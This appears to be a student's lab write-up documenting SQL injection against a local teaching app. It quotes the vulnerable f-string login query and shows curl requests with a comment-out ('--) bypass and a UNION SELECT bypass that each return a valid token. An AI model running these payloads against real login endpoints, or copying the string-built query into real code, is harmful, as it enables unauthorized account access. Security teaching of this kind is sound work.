# Lab 6 — SQL injection: evidence (Task 6-A)

Reproduced live against the seeded starter. The vulnerable sink is the login
route in `app/routers/auth.py`, which builds SQL with f-strings:

```python
rows = query(f"SELECT id, password_hash FROM users WHERE email = '{email}'")
...
rows = query(
    f"SELECT id, password_hash FROM users WHERE email = '{email}' "
    f"AND password_hash = '{hash_password(password)}'"
)
```

## Setup

```bash
rm -f grouppay.db
.venv/bin/uvicorn app.main:app --port 8006
curl -s localhost:8006/health                    
```

Spaces in payloads are URL-encoded as `%20`, or curl rejects the request
before the server sees it. `'` is written literally in the query string.

## Normal behaviour (baseline)

| # | Request | Status | Body |
|---|---------|--------|------|
| 1 | register alice | 200 | `{"email":"alice@x.com"}` |
| 2 | login, correct password | 200 | token for `uid:1` |
| 3 | login, wrong password | 401 | `bad password` |
| 6 | login, unknown email, no injection | 404 | `user not found` |

```bash
BASE=localhost:8006/api
curl -X POST "$BASE/register?email=alice%40x.com&password=secret123"
curl -X POST "$BASE/login?email=alice%40x.com&password=secret123"   # 200, token
curl -X POST "$BASE/login?email=alice%40x.com&password=wrongpass"   # 401
curl -X POST "$BASE/login?email=nobody%40x.com&password=x"          # 404
```

### The normal

```shell
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/register?email=alice%40x.com&password=secret123"
{"email":"alice@x.com"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com&password=secret123" 
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com&password=wrongpass" 
{"detail":"bad password"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=nobody%40x.com&password=x"          
{"detail":"user not found"}mori@pc-moritz:~/git/group-pay> 
```


## Exploit A — comment-out auth bypass

```bash
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com'--&password=anything"
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}
```

**Result:** 200, and the token without putting in the password. This is the result of the password check being commented out by the '--' in the sql statement

## Exploit B — UNION bypass (not a body dump)

```bash
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=x'%20UNION%20SELECT%20id,password_hash%20FROM%20users--&password=x"
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}
```

**Result:** 200, and the token of the only entry in users. The password check also is skippd and the email variable is used to inject a union

## Token returned by all three (identical)

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"
```
